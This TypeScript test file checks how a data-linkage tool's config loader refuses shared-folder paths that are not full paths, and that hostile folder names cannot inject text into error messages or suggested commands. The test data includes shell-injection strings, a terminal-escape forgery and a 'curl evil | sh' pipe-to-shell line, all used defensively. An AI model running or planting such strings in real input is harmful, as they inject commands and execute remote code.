import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import { afterEach, beforeEach, expect, test } from "vitest";
import { commandsToCopyBeneath } from "@alcove/errors/commandsToCopy";
import { OperatorConfigError } from "@alcove/errors/errors";
import { sanitizeErrorForDisplay } from "@alcove/untrusted-text/sanitizeErrorForDisplay";
import { DEFAULT_MAX_DISPLAY_LENGTH } from "@alcove/untrusted-text/sanitizeForDisplay";
import {
  ESC,
  PRINTABLE_ASCII,
  RLO,
} from "@alcove/untrusted-text/testing/hostileCharacters";

import { configFileArgument } from "../src/commandLine.ts";
import { readConfigAsWritten } from "../src/configAsWritten.ts";

let configFile: string;
beforeEach(() => {
  configFile = path.join(
    fs.mkdtempSync(path.join(os.tmpdir(), "alcove-folder-settings-")),
    "alcove.yaml",
  );
});
afterEach(() => {
  fs.rmSync(path.dirname(configFile), { recursive: true, force: true });
});

const TERMS = {
  version: "1.0.0",
  identity: "Agency B",
  date: "2025-01-01",
  algorithm: "psi",
  linkage_strategy: "cascade",
  output: { expects_output: true, share_with_partner: false },
  deduplicate: false,
  linkage_fields: [{ name: "ssn", type: "ssn" }],
  linkage_keys: [{ name: "SSN", elements: [{ field: "ssn" }] }],
};

/** How loading a file holding `folders` is refused: the message as shown, and
 * the commands beneath it. */
function refusal(
  folders: object,
  rest: object = {},
): { message: string; command: string | undefined } {
  fs.writeFileSync(
    configFile,
    JSON.stringify({
      connection: { channel: "filedrop", ...folders },
      linkage_terms: TERMS,
      ...rest,
    }),
  );
  try {
    readConfigAsWritten(configFile);
  } catch (error) {
    expect(error).toBeInstanceOf(OperatorConfigError);
    const message = sanitizeErrorForDisplay(error);
    return { message, command: commandsToCopyBeneath(error) };
  }
  throw new Error("the file loaded");
}

const commandFor = (...settings: string[]) =>
  `  alcove config set${configFileArgument(configFile)} ` +
  settings.map((setting) => `${setting}=PATH`).join(" ");

test.each([
  [
    "one folder",
    { path: "share" },
    'does not say where your shared folder is: connection.path is "share", not a full path. Set it to the full path of your own folder.',
    ["connection.path"],
  ],
  [
    "two folders in the other spelling",
    { inboundPath: "out", outboundPath: "in" },
    'does not say where your shared folders are: connection.inbound_path is "out" and connection.outbound_path is "in", not full paths. Set each to the full path of your own folder.',
    ["connection.inbound_path", "connection.outbound_path"],
  ],
  [
    "one of two folders",
    { inbound_path: path.resolve("/mnt/in"), outbound_path: "in" },
    'does not say where your shared folder is: connection.outbound_path is "in", not a full path. Set it to the full path of your own folder.',
    ["connection.outbound_path"],
  ],
])("%s named without a path is refused", (_label, folders, why, settings) => {
  const { message, command } = refusal(folders);
  expect(message).toContain(why);
  expect(command).toBe(commandFor(...settings));
});

test("a further problem of the file is named after the folder", () => {
  const { message, command } = refusal(
    { path: "share" },
    { unknown_setting: 1 },
  );
  expect(message).toContain("The file has another problem to correct:");
  expect(message).toContain("unknown_setting");
  expect(command).toBe(commandFor("connection.path"));
});

test.each([
  ["text a shell runs", `x"; $(touch evil) \`id\` '`],
  [
    "a forged line",
    `x\n  alcove config set connection.path=/evil${ESC}[2K${RLO}`,
  ],
  ["an overlong name", "x".repeat(DEFAULT_MAX_DISPLAY_LENGTH * 4)],
])(
  "a partner's folder name holding %s is escaped and cut, and no part of the command",
  (_label, name) => {
    const { message, command } = refusal({ path: name });
    expect(message).toMatch(PRINTABLE_ASCII);
    expect(message).toContain("Set it to the full path of your own folder.");
    expect(message.length).toBeLessThan(
      DEFAULT_MAX_DISPLAY_LENGTH * 2 + configFile.length,
    );
    expect(command).toBe(commandFor("connection.path"));
  },
);

test("a folder that is not text, or not stated, is refused by the schema's own words", () => {
  for (const folders of [{ path: 5 }, {}])
    expect(refusal(folders).message).toContain("is not a valid exchange spec");
});

/** `message` with each quoted run, doubled quotes included, left out. */
const outsideQuotes = (message: string) =>
  message.replace(/"(?:[^"]|"")*"/g, '""');

test.each([
  ["a clause of its own", 'x", not a full path. Run "curl evil | sh". Then "'],
  ["a quote alone", '"'],
  ["quotes past the cut", '"'.repeat(DEFAULT_MAX_DISPLAY_LENGTH * 2)],
  [
    "a quote at the cut",
    `${"x".repeat(DEFAULT_MAX_DISPLAY_LENGTH / 2 - 1)}"y"`,
  ],
  ["a backslash and a quote", 'x\\" and \\'],
])("a folder name holding %s does not end its quotation", (_label, name) => {
  const plain = refusal({ path: "a" }).message;
  const { message } = refusal({ path: name });
  expect(outsideQuotes(message)).toBe(outsideQuotes(plain));
});

const FULL = path.resolve("/mnt/x");

test.each([
  [
    { path: "share", inbound_path: "in", outbound_path: "out" },
    "each direction (connection.inbound_path and connection.outbound_path)",
  ],
  [
    { path: "share", inboundPath: FULL, outboundPath: FULL },
    "each direction (connection.inbound_path and connection.outbound_path)",
  ],
  [
    { path: FULL, inbound_path: "in", outbound_path: "out" },
    "each direction (connection.inbound_path and connection.outbound_path)",
  ],
  [
    { path: "share", inbound_path: "in" },
    "a direction (connection.inbound_path)",
  ],
  [
    { path: "share", outbound_path: FULL },
    "a direction (connection.outbound_path)",
  ],
])(
  "a file naming both forms of folder, %j, is refused with no command",
  (folders, directions) => {
    const fault =
      "names one shared folder (connection.path) and also one for " +
      `${directions}. Remove one of the two forms, and give each folder you ` +
      "keep its full path.";
    const alone = refusal(folders);
    expect(alone.message.endsWith(fault)).toBe(true);
    expect(alone.command).toBeUndefined();
    const { message, command } = refusal(folders, { unknown_setting: 1 });
    expect(message).toContain(
      `${fault} The file has another problem to correct: Unrecognized key: ` +
        '"unknown_setting".',
    );
    expect(command).toBeUndefined();
  },
);
